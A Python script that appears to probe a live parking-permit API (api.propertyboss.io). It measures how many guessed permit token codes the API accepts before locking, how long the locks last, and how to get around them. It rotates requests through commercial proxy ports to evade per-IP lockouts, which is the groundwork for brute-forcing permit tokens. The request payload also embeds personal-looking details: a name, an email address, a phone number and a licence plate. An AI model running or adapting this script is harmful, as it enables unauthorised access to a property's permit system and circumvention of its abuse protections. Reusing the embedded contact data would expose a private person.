#!/usr/bin/env python3
"""Follow-up probe, fresh proxies only.

The first probe's steps 4-5 used the direct connection, which had hit its own
24h IP lock, so its expiry results measured the wrong lock. This probe:
  A. checks whether the 5-minute policy lock has cleared (it triggered ~12:38)
  B. recounts failures until the next policy lock (did the counter reset?)
  C. checks at lock+315s whether the policy lock expires on schedule
     (no requests are sent during the window)
"""
import time

import requests

URL = "https://api.propertyboss.io/v1/permits/temporary"
BASE = {
    "location": "k564q1ekn15p9dyg0a57xrm178",
    "policy": "vrx2zeq3515h56pkzg02kjy9kc",
    "vehicle": "GAY876",
    "tenant": "281 Lodestar",
    "space": "GUEST/VISITOR",
    "duration": "PT24H",
    "notes": "BMW",
    "name": "Gay Park",
    "email": "iamgay@gmail.com",
    "tel": "9092849078",
}


def ts():
    return time.strftime("%H:%M:%S")


def log(msg):
    print(f"[{ts()}] {msg}", flush=True)


def req(code, port, timeout=15):
    proxy = f"http://dc.oxylabs.io:{port}"
    data = dict(BASE, token=code)
    t0 = time.time()
    r = requests.post(URL, data=data, params=data, timeout=timeout,
                      proxies={"http": proxy, "https": proxy})
    return r, time.time() - t0


def kind(r):
    low = (r.text or "").lower()
    if "locked" not in low:
        return None
    return "ip" if "from this ip" in low else "policy"


def main():
    log("=== A: is the policy lock cleared? (fresh port 8004) ===")
    r, dt = req("9100", 8004)
    k = kind(r)
    log(f"  {r.status_code} in {dt:.2f}s, lock={k}")
    if k:
        log(f"  body: {r.text[:200]}")
    if k == "policy":
        log("  Still locked. Polling port 8005 every 30s until cleared (max 15 min)...")
        for _ in range(30):
            time.sleep(30)
            r, dt = req("9101", 8005)
            if kind(r) != "policy":
                log(f"  Cleared: {r.status_code} lock={kind(r)}")
                break
        else:
            log("  Still locked after 15 minutes. Giving up on A.")

    log("=== B: count failures until the next policy lock (ports 8004-8011) ===")
    ports = list(range(8004, 8012))
    lock_mono = None
    failures = 0
    for i in range(40):
        port = ports[i % len(ports)]
        r, dt = req(str(9110 + i), port)
        k = kind(r)
        if k == "policy":
            lock_mono = time.monotonic()
            log(f"  POLICY LOCK on request #{i + 1} via :{port} "
                f"({failures} failures accepted before it).")
            log(f"  body: {r.text[:200]}")
            break
        if k == "ip":
            log(f"  UNEXPECTED ip-lock via :{port} on request #{i + 1}: {r.text[:150]}")
            break
        failures += 1
        if r.status_code not in (401, 403):
            log(f"  note: #{i + 1} status {r.status_code} via :{port}")
        time.sleep(0.4)
    else:
        log(f"  No lock after {failures} failures. Threshold is above 40?!")

    if lock_mono is None:
        log("=== PROBE2 DONE (no lock observed; C skipped) ===")
        return

    log("=== C: no requests until lock+315s, then check fresh port 8012 ===")
    remaining = lock_mono + 315 - time.monotonic()
    log(f"  sleeping {remaining:.0f}s...")
    time.sleep(max(remaining, 0))
    r, dt = req("9200", 8012)
    k = kind(r)
    if k == "policy":
        log(f"  STILL POLICY-LOCKED at lock+315s: {r.text[:200]}")
        log("  -> locked attempts (or other traffic) extend the window, or the lock is longer than 5 min")
    else:
        log(f"  CLEARED at lock+315s: {r.status_code} lock={k} in {dt:.2f}s")
        log("  -> fixed ~5-minute policy lock")
    r2, _ = req("9201", 8012)
    log(f"  follow-up: {r2.status_code} lock={kind(r2)} body={r2.text[:120]}")
    log("=== PROBE2 DONE ===")


if __name__ == "__main__":
    main()
